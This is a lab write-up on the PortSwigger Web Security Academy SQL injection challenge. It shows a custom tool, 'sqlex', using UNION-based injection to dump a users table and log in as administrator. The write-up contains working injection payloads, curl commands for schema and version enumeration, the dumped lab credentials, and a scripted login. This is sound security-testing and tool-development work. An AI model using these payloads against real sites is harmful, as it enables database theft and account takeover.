# LAB-23 — PortSwigger Web Security Academy, retrieving data from other tables

**Target** `https://0a98002804fb79f481da80b400f4004d.web-security-academy.net/filter?category=Pets`
**Lab objective** — "This lab contains a SQL injection vulnerability in the product
category filter. The results from the query are returned in the application's response, so
you can use a UNION attack to retrieve data from other tables. […] The database contains a
different table called `users`, with columns called `username` and `password`. To solve the
lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and
use the information to log in as the `administrator` user."
Backend: **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-23-portswigger-union-other-table.txt`](../transcripts/LAB-23-portswigger-union-other-table.txt)
**Instance** ephemeral — Academy labs are torn down after a period of inactivity, so the
URL above no longer resolves. Everything below was captured while it was live.

The third of the UNION sequence and the one that finally pays out. [LAB-21](LAB-21.md)
measured the shape of the query; [LAB-22](LAB-22.md) found a slot in it that carries a
string. Neither returned anything from the database. This lab wants the contents of a
different table entirely, and it is what `--union-dump` was added for.

That matters more than it sounds. Every other extraction path in `sqlex` is inferential —
one request per bit, a few hundred requests for a short string. A UNION is not inference:
the whole table arrives in **one** response. Reading three credential pairs here cost a
single request on top of detection, against the several hundred the blind path would have
spent.

## The injection point

Same category filter, but a different shape from the previous two labs — worth noticing
rather than assuming:

| request | status | bytes |
| --- | --- | --- |
| `category=Pets` | 200 | 9312 |
| `category=Pets'` | 500 | 2485 |
| `category=Pets'--` | 200 | 9311 |
| `category=Pets' AND 1=1--` | 200 | 9319 |
| `category=Pets' AND 1=2--` | 200 | 3949 |
| `category=Pets' ORDER BY 2--` | 200 | 9322 |
| `category=Pets' ORDER BY 3--` | 500 | 2485 |

**Two** columns, not three. Anything carried over from LAB-21 or LAB-22 would have been
wrong, which is the reason the count is measured every run rather than remembered.

## The run

```sh
sqlex -u ".../filter?category=Pets" -b --flush-session -t B --threads 8 -v 2 \
      --union-dump -T users -C 'username,password'
```

One command covers all three steps: `--union-dump` implies `--union-char`, which implies
`--union-cols`. No `--dbms`, no hints; the table and column names come from the lab brief,
which is the only thing given.

## Result

```
  [PROBE] ' UNION SELECT NULL-- wXyW                     HTTP 500   2485 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL-- wXyW                HTTP 200   9398 bytes  accepted
  [PROBE] ' ORDER BY 2-- wXyW                            HTTP 200   9327 bytes  accepted
  [PROBE] ' ORDER BY 3-- wXyW                            HTTP 500   2485 bytes  rejected (HTTP 500)
[INFO] query returns 2 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 2, highest in-range ORDER BY ordinal = 2

  [PROBE] col 1  ' UNION SELECT 'wRHMWn',NULL-- wXyW     HTTP 200   9456 bytes  visible
  [PROBE] col 2  ' UNION SELECT NULL,'wRHMWn'-- wXyW     HTTP 200   9456 bytes  visible
[INFO] columns 1, 2 carry string data (value 'wRHMWn' rendered in the response)

[INFO] union payload: ' UNION SELECT 'GuSILK'||COALESCE(CAST(username AS TEXT),'')||'HOroRU'||COALESCE(CAST(password AS TEXT),'')||'GuSILK',NULL FROM users-- wXyW

[INFO] dumping table 'users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | jf5ilht1amqhdwu1xsi7 |
| carlos        | 0yydft2kr04fooiauadp |
| wiener        | ul33xy4wgvw4dldumj62 |
+---------------+----------------------+
[INFO] 3 rows read through column 1 in a single request

[STATS] 33 requests in 20.9s
```

Thirty-three requests total, of which **one** is the dump. The other thirty-two are
detection and the two preparation steps.

### How the row comes back

Both columns here are text, so either would do; the first usable one is picked. The two
values are concatenated into that single slot and fenced between a random marker:

```sql
' UNION SELECT 'GuSILK'||COALESCE(CAST(username AS TEXT),'')||'HOroRU'
              ||COALESCE(CAST(password AS TEXT),'')||'GuSILK', NULL FROM users--
```

Three decisions in that payload, each of which is a bug if made the other way:

- **Fencing rather than parsing.** The application renders a UNION row through whatever
  template it uses for real rows — tags, HTML escaping, truncation and all. Keying on a
  random marker means the extraction never has to model the page. The marker and separator
  are random per run so they cannot collide with real data, and the payload's own echo is
  stripped from the body first, or the first "row" found would be the request.
- **`CAST` on every column.** A non-text column meeting a string is a type error on
  PostgreSQL and Oracle. Here both are `character varying` and it costs nothing; on a table
  with an integer `id` in the list it is the difference between a dump and a 500.
- **`COALESCE` on every column.** On every back end except MySQL's `CONCAT_WS`, a single
  `NULL` field annihilates the entire concatenation. Without it one user with an empty
  password would not come back as a blank field — that user's whole row would silently
  vanish. That is precisely the class of defect this lab directory exists to catch, so it
  is pinned by a test rather than left to good intentions.

The concatenation is rendered per back end, not assumed. PostgreSQL gets `||` and
`COALESCE`; MySQL gets `CONCAT()` and `IFNULL(CAST(… AS CHAR))`; SQL Server gets `+` and
`ISNULL`; Oracle gets `||` and `NVL`. The transcript runs the local MySQL lab to show the
other form actually firing:

```
[INFO] union payload:  UNION SELECT NULL,CONCAT('DDntJA',CONCAT(IFNULL(CAST(username AS CHAR),''),
                       'fPGwiU',IFNULL(CAST(password AS CHAR),'')),'DDntJA'),NULL,NULL FROM users--
```

## Ground truth

The check is the same attack driven by hand, but shaped differently: instead of
concatenating both fields into one column, put one field in each of the two columns and let
the application render them as it would a product name and price.

```sh
B="https://<instance>.web-security-academy.net"
curl -s -G --data-urlencode "category=Pets' UNION SELECT username,password FROM users--" "$B/filter"
```

```
administrator   jf5ilht1amqhdwu1xsi7
wiener          ul33xy4wgvw4dldumj62
carlos          0yydft2kr04fooiauadp
```

All three pairs match what `sqlex` printed, character for character. Row *order* differs —
the fenced dump and the two-column render are two different result sets and neither is
ordered — which is why the comparison is on the set of pairs, not on position.

The rest of the schema agrees too:

```sh
curl -s -G --data-urlencode "category=Pets' UNION SELECT COUNT(*)::text,NULL FROM users--" "$B/filter"
# 3

curl -s -G --data-urlencode "category=Pets' UNION SELECT string_agg(column_name||'='||data_type,', '),NULL FROM information_schema.columns WHERE table_name='users'--" "$B/filter"
# username=character varying, password=character varying, email=character varying

curl -s -G --data-urlencode "category=Pets' UNION SELECT version(),NULL--" "$B/filter"
# PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by
# gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit
```

Three rows, and a third column (`email`) that the brief never mentioned and `-C` never
asked for — the dump returns what you name, not everything present.

## Solving the lab

The lab grades on being logged in as `administrator`. `sqlex` produced the credential; the
login is plain `curl`:

```sh
CSRF=$(curl -s -c c.txt "$B/login" | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -b c.txt -c c.txt -d "csrf=$CSRF&username=administrator&password=jf5ilht1amqhdwu1xsi7" "$B/login"
curl -s -b c.txt "$B/my-account"
```

```
Your username is: administrator
Congratulations, you solved the lab!
is-solved
```

The instance read `Not solved` before the run. The only thing that came from outside the
tool is the table and column names, which the lab brief states.

## Cost

| Run | Requests | Time |
| --- | --- | --- |
| Cold: detection + count + text column, no dump | 32 | 19.4s |
| Cold: detection + count + text column + dump (the run that got the credentials) | 33 | 20.9s |
| Warm session: same dump, detection replayed | 13 | 7.6s |
| Local MySQL, cold, four columns | 42 | 0.9s |

The two cold runs differ by exactly one request — the dump — and that request is the entire
payload of the attack. For contrast, [LAB-20](LAB-20.md) pulled a comparable credential
table off an Oracle target by inference and spent **650 requests and 147 seconds** doing it.
Same three rows, two columns, roughly the same value lengths. That is the difference between
reading a table and guessing it one bit at a time, and it is why the UNION path was worth
building even though the blind path already worked.

## What this lab added

No defects — the third clean run in a row, which is what the LAB-21 fixes bought. What it
added is the step that returns data:

- **`--union-dump`** with `-T` and `-C` — reads the named columns of the named table out
  through the text column found by `--union-char`, in one request. Implies `--union-char`,
  which implies `--union-cols`, so a single flag runs the whole chain.
- **Backend-native concatenation** — `||`/`CONCAT()`/`+` with `COALESCE`/`IFNULL`/`ISNULL`/
  `NVL` and a text cast per column, pinned per back end by tests.
- **Marker-fenced extraction** — values are recovered by a random fence, not by parsing the
  page, and HTML entities in the recovered fields are decoded (an apostrophe in a username
  comes back as `&#39;` otherwise).
- Rows that do not split into the expected number of fields are counted and reported rather
  than silently dropped or silently mis-split.

Results also land in the session CSV, the same as a blind dump.

## Why this lab is worth having

It closes the loop the previous two opened. `--union-cols` and `--union-char` were
preparation with nothing at the end of them; this is the first time `sqlex` has read a table
without inferring it. It is also the cheapest full compromise in the directory — an unknown
target to the administrator's password in thirty-three requests — and the one place where
the cost of the blind path is visible by direct comparison against a lab that did the same
job the slow way.
